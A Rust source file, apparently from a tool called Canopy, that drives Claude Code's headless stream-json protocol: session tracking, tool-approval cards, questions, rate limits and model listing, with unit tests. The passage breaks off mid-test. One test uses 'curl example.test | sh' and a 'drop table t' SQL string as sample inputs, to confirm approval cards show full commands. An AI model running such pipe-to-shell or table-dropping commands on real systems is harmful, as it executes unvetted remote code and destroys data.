//! `claude -p --input-format stream-json --output-format stream-json`: one long-lived process
//! that takes user messages as lines on stdin and writes events as lines on stdout. Approvals
//! come as `can_use_tool` control requests on the same pipes (`--permission-prompt-tool stdio`).
//! Facts and what is unverified: docs/canopy/harness-notes/headless.md.

use std::collections::{HashMap, HashSet};

use serde_json::{Value, json};

use super::{ApprovalId, BrainCommand, BrainEvent, CallId, Choice, ModelInfo, PlanState, PlanStep, Question, Prompt, Protocol, Step, TokenUsage, ToolCallId, ToolReply, classify_failure, files, one_line};
use crate::orchestrator::{self, SERVER, Tool};
use crate::programs::SessionId;

/// The id of the hook that ends a turn after a successful `act`.
/// What Claude Code says when `--resume` names a session it does not have (found in the 2.1 binary).
const NO_SESSION: &str = "No conversation found with session ID";

const AFTER_ACT: &str = "canopy-after-act";

/// The id of the `get_settings` request.
const SETTINGS: &str = "canopy-settings";

struct Pending {
    tool: String,
    input: Value,
}

#[derive(Default)]
pub struct Claude {
    session: Option<String>,
    /// `SessionLost` went out: the CLI can say so both in its result and as it exits.
    lost: bool,
    turn_active: bool,
    pending: HashMap<ApprovalId, Pending>,
    /// Tools the person answered "always" for in this session.
    always: HashSet<String>,
    next_request: u64,
    /// A rejected rate-limit event came in this turn (its reset time, in unix seconds).
    limit: Option<Option<u64>>,
    /// The `usage` of the turn's latest model call. The `result` line only has the turn's sum.
    last_call: Option<Value>,
    /// The `usage` a model call opened with, until its `message_delta` closes it.
    opened: Option<Value>,
    /// The orchestrator: Canopy serves `look` and `act` over the pipe.
    tools: bool,
    /// The CLI has asked for the tool list, so a message can go out.
    listed: bool,
    /// Messages that wait for that.
    held: Vec<Prompt>,
    /// The `look` and `act` calls that wait for a reply, with the id of their JSON-RPC request.
    calls: HashMap<ToolCallId, Value>,
    /// The `tool_use` ids of those two tools: the chat draws the canvas and one line, not chips.
    hidden: HashSet<String>,
    /// The next hook call ends the turn.
    quiet: bool,
    /// A `look` or `act` of this turn failed, so it does not end quietly: the model has to say so.
    failed: bool,
}

impl Claude {
    pub fn new(tools: bool) -> Self { Self { tools, ..Self::default() } }

    fn send_user(&mut self, prompt: Prompt, step: &mut Step) {
        if self.tools && !self.listed { self.held.push(prompt); } else { step.writes.push(Self::user_line(&prompt)); }
    }

    fn ready(&mut self, step: &mut Step) {
        self.listed = true;
        step.writes.extend(std::mem::take(&mut self.held).iter().map(Self::user_line));
    }

    /// The answer to one JSON-RPC request of our in-process MCP server.
    fn mcp_reply(request_id: &str, rpc_id: &Value, result: Value) -> String {
        Self::answer(request_id, json!({"mcp_response": {"jsonrpc": "2.0", "id": rpc_id, "result": result}}))
    }

    fn tool_content(reply: &ToolReply) -> Value {
        use base64::Engine as _;
        let mut content = vec![json!({"type": "text", "text": reply.text})];
        if let Some(png) = &reply.image {
            content.push(json!({"type": "image", "data": base64::engine::general_purpose::STANDARD.encode(png), "mimeType": "image/png"}));
        }
        json!({"content": content, "isError": !reply.ok})
    }

    /// The MCP protocol of the two tools, carried in the CLI's control requests.
    fn mcp(&mut self, request_id: &str, message: &Value, step: &mut Step) {
        let rpc_id = message["id"].clone();
        let result = match message["method"].as_str() {
            Some("initialize") => json!({"protocolVersion": message["params"]["protocolVersion"], "capabilities": {"tools": {}},
                "serverInfo": {"name": SERVER, "version": env!("CARGO_PKG_VERSION")}}),
            Some("tools/list") => json!({"tools": orchestrator::definitions().iter()
                .map(|t| json!({"name": t.name, "description": t.description, "inputSchema": t.schema})).collect::<Vec<_>>()}),
            Some("tools/call") => {
                let name = message["params"]["name"].as_str().unwrap_or_default();
                let id = ToolCallId(request_id.to_owned());
                match Tool::parse(name) {
                    Some(tool) => {
                        self.calls.insert(id.clone(), rpc_id);
                        step.events.push(BrainEvent::Tool { id, tool, args: message["params"]["arguments"].clone() });
                        return;
                    }
                    None => Self::tool_content(&ToolReply::error(format!("no tool \"{name}\": the tools are look and act"))),
                }
            }
            _ => json!({}),
        };
        step.writes.push(Self::mcp_reply(request_id, &rpc_id, result));
        if message["method"] == "tools/list" { self.ready(step); }
    }

    fn user_line(prompt: &Prompt) -> String {
        json!({"type": "user", "message": {"role": "user", "content": files::anthropic_content(prompt)}}).to_string()
    }

    fn answer(request_id: &str, body: Value) -> String {
        json!({"type": "control_response", "response": {"subtype": "success", "request_id": request_id, "response": body}}).to_string()
    }

    fn allow(request_id: &str, input: &Value) -> String {
        Self::answer(request_id, json!({"behavior": "allow", "updatedInput": input}))
    }

    fn deny(request_id: &str) -> String {
        Self::answer(request_id, json!({"behavior": "deny", "message": "The person declined this in Canopy."}))
    }

    fn blocks(message: &Value) -> impl Iterator<Item = &Value> {
        message["content"].as_array().into_iter().flatten()
    }

    fn call_id(value: &Value) -> CallId { CallId(value.as_str().unwrap_or_default().to_owned()) }

    /// A sub-agent's own messages: its tool calls are steps of the call that runs it, and its text
    /// is not the orchestrator's.
    fn sub_agent(parent: &str, value: &Value, step: &mut Step) {
        for block in Self::blocks(&value["message"]).filter(|b| b["type"] == "tool_use") {
            let name = block["name"].as_str().unwrap_or("tool");
            let text = format!("{name} {}", summarize(name, &block["input"]));
            step.events.push(BrainEvent::Progress { id: CallId(parent.to_owned()), text: text.trim_end().to_owned() });
        }
    }

    /// The plan in a `TodoWrite` call.
    fn plan(input: &Value) -> Option<Vec<PlanStep>> {
        Some(input["todos"].as_array()?.iter().map(|t| PlanStep {
            text: t["content"].as_str().unwrap_or_default().to_owned(),
            state: match t["status"].as_str() { Some("completed") => PlanState::Done, Some("in_progress") => PlanState::Running, _ => PlanState::Pending },
        }).collect())
    }

    /// The questions of an `AskUserQuestion` call. Its answers are keyed by the question's text.
    fn questions(input: &Value) -> Vec<Question> {
        let text = |v: &Value| v.as_str().unwrap_or_default().to_owned();
        input["questions"].as_array().into_iter().flatten().map(|q| Question {
            id: text(&q["question"]), text: text(&q["question"]), multi: q["multiSelect"] == true,
            options: q["options"].as_array().into_iter().flatten()
                .map(|o| Choice { label: text(&o["label"]), description: text(&o["description"]) }).collect(),
        }).collect()
    }

    /// Whether a `tool_use` block is one of Canopy's two tools.
    fn ours(name: &str) -> bool { name.starts_with("mcp__") && Tool::parse(name).is_some() }

    fn assistant(&mut self, value: &Value, step: &mut Step) {
        if let Some(parent) = value["parent_tool_use_id"].as_str() { return Self::sub_agent(parent, value, step); }
        if value["message"]["usage"].is_object() { self.last_call = Some(value["message"]["usage"].clone()); }
        for block in Self::blocks(&value["message"]) {
            match block["type"].as_str() {
                Some("text") => {
                    let text = block["text"].as_str().unwrap_or("");
                    if !text.trim().is_empty() { step.events.push(BrainEvent::Text(text.to_owned())); }
                }
                Some("tool_use") => {
                    let name = block["name"].as_str().unwrap_or("tool").to_owned();
                    if Self::ours(&name) {
                        self.hidden.insert(block["id"].as_str().unwrap_or_default().to_owned());
                        continue;
                    }
                    if let Some(plan) = Self::plan(&block["input"]).filter(|_| name == "TodoWrite") { step.events.push(BrainEvent::Plan(plan)); }
                    step.events.push(BrainEvent::ToolCall { id: Self::call_id(&block["id"]), summary: summarize(&name, &block["input"]), name });
                }
                Some("thinking") => {
                    let text = block["thinking"].as_str().unwrap_or("");
                    if !text.trim().is_empty() { step.events.push(BrainEvent::Reasoning(text.to_owned())); }
                }
                _ => {}
            }
        }
    }

    fn tool_results(&mut self, value: &Value, step: &mut Step) {
        if value["parent_tool_use_id"].is_string() { return; }
        for block in Self::blocks(&value["message"]) {
            if block["type"] != "tool_result" || self.hidden.remove(block["tool_use_id"].as_str().unwrap_or_default()) { continue; }
            let text = match &block["content"] {
                Value::String(s) => s.clone(),
                Value::Array(parts) => parts.iter().filter_map(|p| p["text"].as_str()).collect::<Vec<_>>().join("\n"),
                _ => String::new(),
            };
            step.events.push(BrainEvent::ToolResult { id: Self::call_id(&block["tool_use_id"]), ok: block["is_error"] != true, summary: one_line(&text, 120) });
        }
    }

    fn result(&mut self, value: &Value, step: &mut Step) {
        self.turn_active = false;
        self.failed = false;
        if let Some(id) = value["session_id"].as_str() { self.note_session(id, step); }
        let limit = self.limit.take();
        if value["is_error"] == true {
            let text = value["result"].as_str().unwrap_or("").to_owned();
            let lower = text.to_lowercase();
            if text.contains(NO_SESSION) || value["errors"].as_array().into_iter().flatten().any(|e| e.as_str().is_some_and(|e| e.contains(NO_SESSION))) {
                step.events.extend(self.session_lost());
            } else if limit.is_some() {
                // Already reported when the limit event arrived.
            } else if lower.contains("limit") && ["reached", "hit", "exceeded"].iter().any(|w| lower.contains(w)) {
                step.events.push(BrainEvent::LimitHit { reset: None });
            } else {
                let message = if text.is_empty() { format!("The turn failed ({}).", value["subtype"].as_str().unwrap_or("error")) } else { text };
                step.events.push(BrainEvent::Error { fix: classify_failure(&message), message });
            }
        }
        let turn = &value["usage"];
        let last = self.last_call.take();
        let count = |key: &str| last.as_ref().unwrap_or(turn)[key].as_u64().unwrap_or(0);
        let total = |key: &str| turn[key].as_u64().unwrap_or(0);
        step.events.push(BrainEvent::TurnDone {
            usage: TokenUsage {
                input: count("input_tokens"), output: total("output_tokens"),
                cache_read: count("cache_read_input_tokens"), cache_write: count("cache_creation_input_tokens"),
                window: value["modelUsage"].as_object().into_iter().flat_map(|m| m.values()).filter_map(|m| m["contextWindow"].as_u64()).max().unwrap_or(0),
                turn_total: ["input_tokens", "output_tokens", "cache_read_input_tokens", "cache_creation_input_tokens"].map(total).iter().sum(),
            },
            cost: value["total_cost_usd"].as_f64(),
        });
    }

    fn session_lost(&mut self) -> Option<BrainEvent> {
        (!std::mem::replace(&mut self.lost, true)).then_some(BrainEvent::SessionLost)
    }

    fn note_session(&mut self, id: &str, step: &mut Step) {
        if self.session.as_deref() != Some(id) {
            self.session = Some(id.to_owned());
            step.events.push(BrainEvent::SessionStarted { session: SessionId(id.to_owned()) });
        }
    }

    /// One call of the model is over at its `message_delta`, which has the reply's tokens.
    fn model_call(&mut self, event: &Value, step: &mut Step) {
        match event["type"].as_str() {
            Some("message_start") => self.opened = Some(event["message"]["usage"].clone()),
            Some("message_delta") => if let Some(open) = self.opened.take() {
                let count = |key: &str| event["usage"][key].as_u64().or_else(|| open[key].as_u64()).unwrap_or(0);
                step.events.push(BrainEvent::ModelCall(TokenUsage {
                    input: count("input_tokens"), output: count("output_tokens"), cache_read: count("cache_read_input_tokens"),
                    cache_write: count("cache_creation_input_tokens"), window: 0, turn_total: 0,
                }));
            },
            _ => {}
        }
    }

    fn control_request(&mut self, value: &Value, step: &mut Step) {
        let Some(request_id) = value["request_id"].as_str() else { return };
        let request = &value["request"];
        match request["subtype"].as_str() {
            Some("mcp_message") if self.tools => return self.mcp(request_id, &request["message"], step),
            Some("hook_callback") if request["callback_id"] == AFTER_ACT => {
                let answer = if std::mem::take(&mut self.quiet) { json!({"continue": false, "stopReason": "Done"}) } else { json!({}) };
                step.writes.push(Self::answer(request_id, answer));
                return;
            }
            _ => {}
        }
        if request["subtype"] != "can_use_tool" {
            step.writes.push(json!({"type": "control_response", "response": {
                "subtype": "error", "request_id": request_id, "error": "Canopy does not handle this request."}}).to_string());
            return;
        }
        let tool = request["tool_name"].as_str().unwrap_or("tool").to_owned();
        let input = request["input"].clone();
        // Our own tools never ask here: Canopy asks before a list that destroys something.
        if self.tools && Self::ours(&tool) {
            step.writes.push(Self::allow(request_id, &input));
            return;
        }
        if tool == "AskUserQuestion" {
            let id = ApprovalId(request_id.to_owned());
            step.events.push(BrainEvent::Question { id: id.clone(), questions: Self::questions(&input) });
            self.pending.insert(id, Pending { tool, input });
            return;
        }
        if self.always.contains(&tool) {
            step.writes.push(Self::allow(request_id, &input));
            return;
        }
        let id = ApprovalId(request_id.to_owned());
        step.events.push(BrainEvent::ApprovalRequest { id: id.clone(), detail: asked(&tool, &input), tool: tool.clone() });
        self.pending.insert(id, Pending { tool, input });
    }
}

impl Protocol for Claude {
    fn init(&mut self) -> Step {
        let mut step = Step::default();
        if self.tools {
            step.writes.push(json!({"type": "control_request", "request_id": "canopy-init", "request": {"subtype": "initialize",
                "hooks": {"PostToolUse": [{"matcher": format!("mcp__{SERVER}__act"), "hookCallbackIds": [AFTER_ACT]}]}}}).to_string());
            // What it runs at, for the chat to show. No turn runs.
            step.writes.push(json!({"type": "control_request", "request_id": SETTINGS, "request": {"subtype": "get_settings"}}).to_string());
        }
        step
    }

    fn line(&mut self, line: &str) -> Step {
        let mut step = Step::default();
        let Ok(value) = serde_json::from_str::<Value>(line) else { return step };
        match value["type"].as_str() {
            Some("system") if value["subtype"] == "init" => {
                if let Some(id) = value["session_id"].as_str() { self.note_session(id, &mut step); }
            }
            Some("stream_event") => {
                self.turn_active = true;
                let event = &value["event"];
                if value["parent_tool_use_id"].is_null() { self.model_call(event, &mut step); }
                if value["parent_tool_use_id"].is_null() && event["type"] == "content_block_delta" {
                    let delta = &event["delta"];
                    if let Some(text) = delta["text"].as_str().filter(|_| delta["type"] == "text_delta") { step.events.push(BrainEvent::TextDelta(text.to_owned())); }
                    if let Some(text) = delta["thinking"].as_str().filter(|t| !t.is_empty() && delta["type"] == "thinking_delta") {
                        step.events.push(BrainEvent::ReasoningDelta(text.to_owned()));
                    }
                }
            }
            Some("assistant") => { self.turn_active = true; self.assistant(&value, &mut step); }
            Some("user") => self.tool_results(&value, &mut step),
            // Without the hook the turns would not end quietly, but the message still has to go.
            Some("control_response") if value["response"]["request_id"] == "canopy-init" && value["response"]["subtype"] == "error" => {
                step.events.push(BrainEvent::Error { message: "Claude Code did not accept Canopy's tools. Update the CLI.".into(), fix: super::Fix::None });
                self.ready(&mut step);
            }
            // An error, or a reply without it, leaves the effort unknown.
            Some("control_response") if value["response"]["request_id"] == SETTINGS => {
                if let Some(effort) = value["response"]["response"]["applied"]["effort"].as_str() {
                    step.events.push(BrainEvent::Applied { effort: effort.to_owned() });
                }
            }
            Some("result") => self.result(&value, &mut step),
            Some("rate_limit_event") => {
                let info = &value["rate_limit_info"];
                if info["status"] == "rejected" {
                    let reset = info["resetsAt"].as_u64().map(|t| if t > 1_000_000_000_000 { t / 1000 } else { t });
                    self.limit = Some(reset);
                    step.events.push(BrainEvent::LimitHit { reset });
                }
            }
            Some("control_request") => self.control_request(&value, &mut step),
            Some("control_cancel_request") => {
                if let Some(id) = value["request_id"].as_str() {
                    let id = ApprovalId(id.to_owned());
                    if self.pending.remove(&id).is_some() { step.events.push(BrainEvent::ApprovalCancelled { id }); }
                }
            }
            _ => {}
        }
        step
    }

    fn command(&mut self, command: BrainCommand) -> Step {
        let mut step = Step::default();
        match command {
            // A line sent mid-turn is queued by the CLI: that is how Steer works here.
            BrainCommand::SendUser(text) | BrainCommand::Steer(text) => {
                self.turn_active = true;
                self.quiet = false;
                self.send_user(text, &mut step);
            }
            BrainCommand::ToolReply { id, reply } => {
                if let Some(rpc_id) = self.calls.remove(&id) {
                    self.failed |= !reply.ok;
                    self.quiet = reply.ok && reply.end && !self.failed;
                    step.writes.push(Self::mcp_reply(&id.0, &rpc_id, Self::tool_content(&reply)));
                }
            }
            // Still held back for the tool list: nothing has gone to the CLI, so the turn ends here.
            BrainCommand::Interrupt if !self.held.is_empty() => {
                self.held.clear();
                self.turn_active = false;
                step.events.push(BrainEvent::TurnDone { usage: TokenUsage::default(), cost: None });
            }
            BrainCommand::Interrupt => {
                self.next_request += 1;
                step.writes.push(json!({"type": "control_request", "request_id": format!("canopy-{}", self.next_request),
                    "request": {"subtype": "interrupt"}}).to_string());
            }
            BrainCommand::Answer { id, answers } => {
                if let Some(Pending { mut input, .. }) = self.pending.remove(&id) {
                    input["answers"] = answers.into_iter().map(|(q, a)| (q, Value::from(a.join(", ")))).collect::<serde_json::Map<_, _>>().into();
                    step.writes.push(Self::allow(&id.0, &input));
                }
            }
            BrainCommand::Approve { id, allow, always } => {
                if let Some(Pending { tool, input }) = self.pending.remove(&id) {
                    if allow && always { self.always.insert(tool); }
                    step.writes.push(if allow { Self::allow(&id.0, &input) } else { Self::deny(&id.0) });
                }
            }
        }
        step
    }

    fn exited(&mut self, stderr: &str, success: bool) -> Vec<BrainEvent> {
        let mut events = vec![];
        if stderr.contains(NO_SESSION) {
            events.extend(self.session_lost());
        } else if !success {
            let message = if stderr.trim().is_empty() { "The brain stopped unexpectedly.".to_owned() } else { one_line(stderr.trim(), 300) };
            events.push(BrainEvent::Error { fix: classify_failure(stderr), message });
        }
        if self.turn_active {
            events.push(BrainEvent::TurnDone { usage: TokenUsage::default(), cost: None });
        }
        events
    }
}

/// The input field that says what a known tool works on.
fn subject(tool: &str) -> &'static str {
    match tool {
        "Bash" => "command",
        "Read" | "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => "file_path",
        "Grep" | "Glob" => "pattern",
        "WebFetch" => "url",
        "WebSearch" => "query",
        _ => "",
    }
}

/// What an approval card shows, all of it: the person approves this, so nothing is cut. A known
/// tool shows its command, path or pattern. Any other (one added by `orchestrator.inherit`) shows
/// every field, since Canopy cannot tell which one matters.
fn asked(tool: &str, input: &Value) -> String {
    if let Some(text) = input[subject(tool)].as_str() { return text.to_owned(); }
    let Some(fields) = input.as_object() else { return String::new() };
    fields.iter().map(|(name, value)| match value.as_str() {
        Some(text) => format!("{name}: {text}"),
        None => format!("{name}: {value}"),
    }).collect::<Vec<_>>().join("\n")
}

/// A tool call as one line: the command, path or pattern it works on.
pub fn summarize(tool: &str, input: &Value) -> String {
    let text = input[subject(tool)].as_str().map(str::to_owned).or_else(|| {
        input.as_object().and_then(|o| o.values().find_map(|v| v.as_str().map(str::to_owned)))
    });
    one_line(&text.unwrap_or_default(), 100)
}

/// The models Claude Code offers this account, from its answer to `initialize`.
pub fn list_models(argv: &[String], cwd: &std::path::Path) -> Result<Vec<ModelInfo>, String> {
    let init = json!({"type": "control_request", "request_id": "models", "request": {"subtype": "initialize"}});
    let reply = super::ask(argv, cwd, &[init], |v| v["type"] == "control_response")?;
    let models = parse_models(&reply["response"]["response"]);
    if models.is_empty() { Err("this version of the CLI lists no models".into()) } else { Ok(models) }
}

/// `displayName` is only the family ("Opus"); the description opens with the full name
/// ("Opus 5.6 \u{b7} For complex work"). The `default` entry repeats another model, so it only marks that one.
fn parse_models(result: &Value) -> Vec<ModelInfo> {
    let all = || result["models"].as_array().into_iter().flatten();
    let default = all().find(|m| m["value"] == "default").and_then(|m| m["resolvedModel"].as_str());
    all().filter(|m| m["value"] != "default").filter_map(|m| {
        let id = m["value"].as_str()?.to_owned();
        let family = m["displayName"].as_str().unwrap_or(&id);
        let full = m["description"].as_str().and_then(|d| d.split(" \u{b7} ").next()).filter(|name| name.starts_with(family));
        Some(ModelInfo {
            text_only: false,
            name: one_line(full.unwrap_or(family), 80),
            efforts: m["supportedEffortLevels"].as_array().into_iter().flatten().filter_map(|e| e.as_str().map(str::to_owned)).collect(),
            default_effort: None,
            is_default: default.is_some() && m["resolvedModel"].as_str() == default,
            id,
        })
    }).collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::brain::Prompt;
    use crate::brain::fixture;

    fn run(name: &str, protocol: &mut Claude) -> Vec<BrainEvent> {
        fixture(name).lines().flat_map(|l| protocol.line(l).events).collect()
    }

    /// Recorded from Claude Code 2.1.356, trimmed to the fields read.
    fn events(lines: &[Value]) -> Vec<BrainEvent> {
        let mut claude = Claude::default();
        lines.iter().flat_map(|l| claude.line(&l.to_string()).events).collect()
    }

    #[test]
    fn context_is_the_last_call_and_the_turn_is_the_sum() {
        let call = |cached: u64| json!({"type": "assistant", "parent_tool_use_id": null, "message": {"content": [], "usage": {"input_tokens": 10, "cache_read_input_tokens": cached, "cache_creation_input_tokens": 5}}});
        let helper = json!({"type": "assistant", "parent_tool_use_id": "toolu_1", "message": {"content": [], "usage": {"input_tokens": 9}}});
        let result = json!({"type": "result", "usage": {"input_tokens": 20, "output_tokens": 30, "cache_read_input_tokens": 170_000, "cache_creation_input_tokens": 10}});
        let events = events(&[call(80_000), call(90_000), helper, result]);
        assert_eq!(events, [BrainEvent::TurnDone { cost: None, usage: TokenUsage { input: 10, output: 30, cache_read: 90_000, cache_write: 5, window: 0, turn_total: 170_060 } }]);
    }

    #[test]
    fn thinking_and_the_plan_reach_the_chat() {
        let delta = json!({"type": "stream_event", "parent_tool_use_id": null, "event": {"type": "content_block_delta", "delta": {"type": "thinking_delta", "thinking": "Look"}}});
        let message = json!({"type": "assistant", "parent_tool_use_id": null, "message": {"content": [
            {"type": "thinking", "thinking": "Look first."}, {"type": "thinking", "thinking": ""},
            {"type": "tool_use", "id": "t", "name": "TodoWrite", "input": {"todos": [{"content": "Look", "status": "completed"}, {"content": "Act", "status": "in_progress"}]}}]}});
        let events = events(&[delta, message]);
        assert_eq!(events[..3], [BrainEvent::ReasoningDelta("Look".into()), BrainEvent::Reasoning("Look first.".into()), BrainEvent::Plan(vec![
            PlanStep { text: "Look".into(), state: PlanState::Done }, PlanStep { text: "Act".into(), state: PlanState::Running }])]);
        assert_eq!(events.len(), 4, "and the call itself: {events:?}");
    }

    #[test]
    fn a_sub_agent_is_progress_of_its_call_not_the_orchestrator_speaking() {
        let said = json!({"type": "assistant", "parent_tool_use_id": "toolu_1", "message": {"content": [
            {"type": "text", "text": "I am the helper"}, {"type": "tool_use", "id": "x", "name": "Bash", "input": {"command": "ls"}}]}});
        let got = json!({"type": "user", "parent_tool_use_id": "toolu_1", "message": {"content": [{"type": "tool_result", "tool_use_id": "x", "content": "a"}]}});
        assert_eq!(events(&[said, got]), [BrainEvent::Progress { id: CallId("toolu_1".into()), text: "Bash ls".into() }]);
    }

    #[test]
    fn a_question_is_answered_through_its_tool_input() {
        let mut claude = Claude::default();
        let ask = json!({"type": "control_request", "request_id": "r1", "request": {"subtype": "can_use_tool", "tool_name": "AskUserQuestion", "input": {"questions": [
            {"question": "Which?", "header": "Pick", "multiSelect": true, "options": [{"label": "A", "description": "first"}, {"label": "B", "description": ""}]}]}}});
        let events = claude.line(&ask.to_string()).events;
        let [BrainEvent::Question { id, questions }] = events.as_slice() else { panic!("{events:?}") };
        assert_eq!((questions[0].id.as_str(), questions[0].multi, questions[0].options.len()), ("Which?", true, 2));
        let sent = claude.command(BrainCommand::Answer { id: id.clone(), answers: [("Which?".to_owned(), vec!["A".to_owned(), "B".to_owned()])].into() }).writes;
        let reply: Value = serde_json::from_str(&sent[0]).unwrap();
        let input = &reply["response"]["response"]["updatedInput"];
        assert_eq!(input["answers"], json!({"Which?": "A, B"}));
        assert!(input["questions"].is_array(), "the questions go back with the answers");
    }

    #[test]
    fn models_get_their_full_names_and_the_default_is_marked() {
        let reply: Value = serde_json::from_str(&fixture("claude-models.json")).unwrap();
        let models = parse_models(&reply);
        let names: Vec<_> = models.iter().map(|m| (m.id.as_str(), m.name.as_str(), m.is_default)).collect();
        assert_eq!(names, [("opus", "Opus 5.6", true), ("fable", "Fable 5.2", false), ("sonnet", "Sonnet 5.6", false), ("haiku", "Haiku 5.5", false)]);
        assert_eq!(models[0].efforts, ["low", "medium", "high", "xhigh", "max"]);
        let odd = json!({"models": [{"value": "custom", "displayName": "Mine", "description": "No name here"}]});
        assert_eq!(parse_models(&odd)[0].name, "Mine");
    }

    #[test]
    fn the_process_is_asked_which_effort_it_runs_at() {
        assert!(Claude::new(true).init().writes[1].contains("\"get_settings\""));
        let reply = |response: Value| events(&[json!({"type": "control_response", "response": response})]);
        let applied = |effort: Value| reply(json!({"subtype": "success", "request_id": "canopy-settings",
            "response": {"effective": {}, "applied": {"model": "claude-opus-5-6", "effort": effort}}}));
        assert_eq!(applied(json!("medium")), [BrainEvent::Applied { effort: "medium".into() }]);
        // A CLI that does not know the request, or says nothing, leaves it unknown and says nothing.
        assert_eq!(applied(Value::Null), []);
        assert_eq!(reply(json!({"subtype": "error", "request_id": "canopy-settings", "error": "Unsupported control request subtype: get_settings"})), []);
    }

    #[test]
    fn a_turn_becomes_events() {
        let events = run("claude-turn.jsonl", &mut Claude::default());
        assert_eq!(events[0], BrainEvent::SessionStarted { session: SessionId("c0ffee00-0000-4000-8000-000000000001".into()) });
        assert_eq!(events[1], BrainEvent::TextDelta("Let me ".into()));
        assert_eq!(events[2], BrainEvent::TextDelta("look.".into()));
        assert_eq!(events[3], BrainEvent::Text("Let me look.".into()));
        assert_eq!(events[4], BrainEvent::ToolCall { id: CallId("toolu_01".into()), name: "Bash".into(), summary: "canopy pane list".into() });
        assert_eq!(events[5], BrainEvent::ToolResult { id: CallId("toolu_01".into()), ok: true, summary: "t1 claude working".into() });
        assert_eq!(events[6], BrainEvent::ToolResult { id: CallId("toolu_02".into()), ok: false, summary: "No such pane".into() });
        assert_eq!(events[7], BrainEvent::Text("Two panes are open.".into()));
        assert_eq!(events[8], BrainEvent::TurnDone {
            usage: TokenUsage { input: 1200, output: 85, cache_read: 4000, cache_write: 300, window: 0, turn_total: 5585 }, cost: Some(0.0123) });
        assert_eq!(events.len(), 9, "{events:?}");
    }

    #[test]
    fn approvals_round_trip_and_always_remembers_the_tool() {
        let mut claude = Claude::default();
        let request = fixture("claude-approval.jsonl").lines().next().unwrap().to_owned();
        let step = claude.line(&request);
        let id = ApprovalId("req_1".into());
        assert_eq!(step.events, [BrainEvent::ApprovalRequest { id: id.clone(), tool: "Bash".into(), detail: "git push origin main".into() }]);
        let answer = claude.command(BrainCommand::Approve { id: id.clone(), allow: true, always: true });
        let sent: Value = serde_json::from_str(&answer.writes[0]).unwrap();
        assert_eq!(sent["type"], "control_response");
        assert_eq!(sent["response"]["request_id"], "req_1");
        assert_eq!(sent["response"]["response"]["behavior"], "allow");
        assert_eq!(sent["response"]["response"]["updatedInput"]["command"], "git push origin main");
        // The same tool again is answered without asking.
        let again = claude.line(&request.replace("req_1", "req_2"));
        assert!(again.events.is_empty() && again.writes[0].contains("\"allow\"") && again.writes[0].contains("req_2"));
        // A deny says why; an answer to an unknown id writes nothing.
        let mut other = Claude::default();
        other.line(&request);
        let denied = other.command(BrainCommand::Approve { id: id.clone(), allow: false, always: false });
        assert!(denied.writes[0].contains("\"deny\"") && denied.writes[0].contains("declined"));
        assert!(other.command(BrainCommand::Approve { id, allow: true, always: false }).writes.is_empty());
    }

    #[test]
    fn a_withdrawn_request_cancels_the_card() {
        let mut claude = Claude::default();
        let lines: Vec<String> = fixture("claude-approval.jsonl").lines().map(str::to_owned).collect();
        claude.line(&lines[0]);
        assert_eq!(claude.line(&lines[1]).events, [BrainEvent::ApprovalCancelled { id: ApprovalId("req_1".into()) }]);
        assert!(claude.line(&lines[1]).events.is_empty(), "only once");
    }

    #[test]
    fn a_rejected_limit_is_a_limit_hit_not_an_error() {
        let mut events = run("claude-limit.jsonl", &mut Claude::default());
        events.retain(|e| !matches!(e, BrainEvent::SessionStarted { .. }));
        assert_eq!(events[0], BrainEvent::LimitHit { reset: Some(1766240400) });
        assert!(matches!(events[1], BrainEvent::TurnDone { .. }), "one limit event, then the turn ends: {events:?}");
        assert_eq!(events.len(), 2);
        assert!(!events.iter().any(|e| matches!(e, BrainEvent::Error { .. })));
    }

    #[test]
    fn commands_become_lines() {
        let mut claude = Claude::default();
        let user: Value = serde_json::from_str(&claude.command(BrainCommand::SendUser("hi \"there\"".into())).writes[0]).unwrap();
        assert_eq!((user["type"].as_str(), user["message"]["role"].as_str(), user["message"]["content"].as_str()),
            (Some("user"), Some("user"), Some("hi \"there\"")));
        let stop: Value = serde_json::from_str(&claude.command(BrainCommand::Interrupt).writes[0]).unwrap();
        assert_eq!((stop["type"].as_str(), stop["request"]["subtype"].as_str()), (Some("control_request"), Some("interrupt")));
        assert_eq!(claude.command(BrainCommand::Steer("also".into())).writes.len(), 1);
    }

    #[test]
    fn a_session_that_cannot_be_resumed_is_reported_lost_once() {
        let mut claude = Claude::default();
        claude.command(BrainCommand::SendUser("go".into()));
        let result = json!({"type": "result", "subtype": "error_during_execution", "is_error": true, "errors": ["No conversation found with session ID: old"]});
        let events = claude.line(&result.to_string()).events;
        assert!(matches!(events.as_slice(), [BrainEvent::SessionLost, BrainEvent::TurnDone { .. }]), "{events:?}");
        assert!(claude.exited("No conversation found with session ID: old", false).is_empty(), "already said");
        // A CLI that only writes it to stderr and exits.
        let mut claude = Claude::default();
        claude.command(BrainCommand::SendUser("go".into()));
        let events = claude.exited("No conversation found with session ID: old\n", false);
        assert!(matches!(events.as_slice(), [BrainEvent::SessionLost, BrainEvent::TurnDone { .. }]), "{events:?}");
    }

    #[test]
    fn stop_before_the_tools_are_listed_drops_the_message() {
        let mut claude = Claude::new(true);
        claude.init();
        claude.command(BrainCommand::SendUser("go".into()));
        let step = claude.command(BrainCommand::Interrupt);
        assert!(step.writes.is_empty() && matches!(step.events.as_slice(), [BrainEvent::TurnDone { .. }]), "{:?}", step.events);
    }

    #[test]
    fn junk_lines_are_ignored_and_a_crash_mid_turn_ends_it() {
        let mut claude = Claude::default();
        assert!(claude.line("not json").events.is_empty());
        claude.command(BrainCommand::SendUser("go".into()));
        let events = claude.exited("boom", false);
        assert!(matches!(&events[0], BrainEvent::Error { message, .. } if message == "boom"));
        assert!(matches!(events[1], BrainEvent::TurnDone { .. }));
        assert!(Claude::default().exited("", true).is_empty());
    }

    #[test]
    fn tool_summaries_are_one_short_line() {
        assert_eq!(summarize("Read", &json!({"file_path": "/a/b.rs"})), "/a/b.rs");
        assert_eq!(summarize("Other", &json!({"x": 1, "y": "first\nsecond"})), "first");
        assert_eq!(summarize("Bash", &json!({"command": "x".repeat(300)})).chars().count(), 100);
    }

    #[test]
    fn an_approval_card_gets_the_whole_command() {
        let command = format!("echo {}\ncurl example.test | sh", "x".repeat(300));
        assert_eq!(asked("Bash", &json!({"command": command, "description": "say x"})), command);
        assert_eq!(asked("mcp__db__run", &json!({"name": "prod", "sql": "select 1;\ndrop table t", "force": true})),
            "name: prod\nsql: select 1;\ndrop table t\nforce: true");
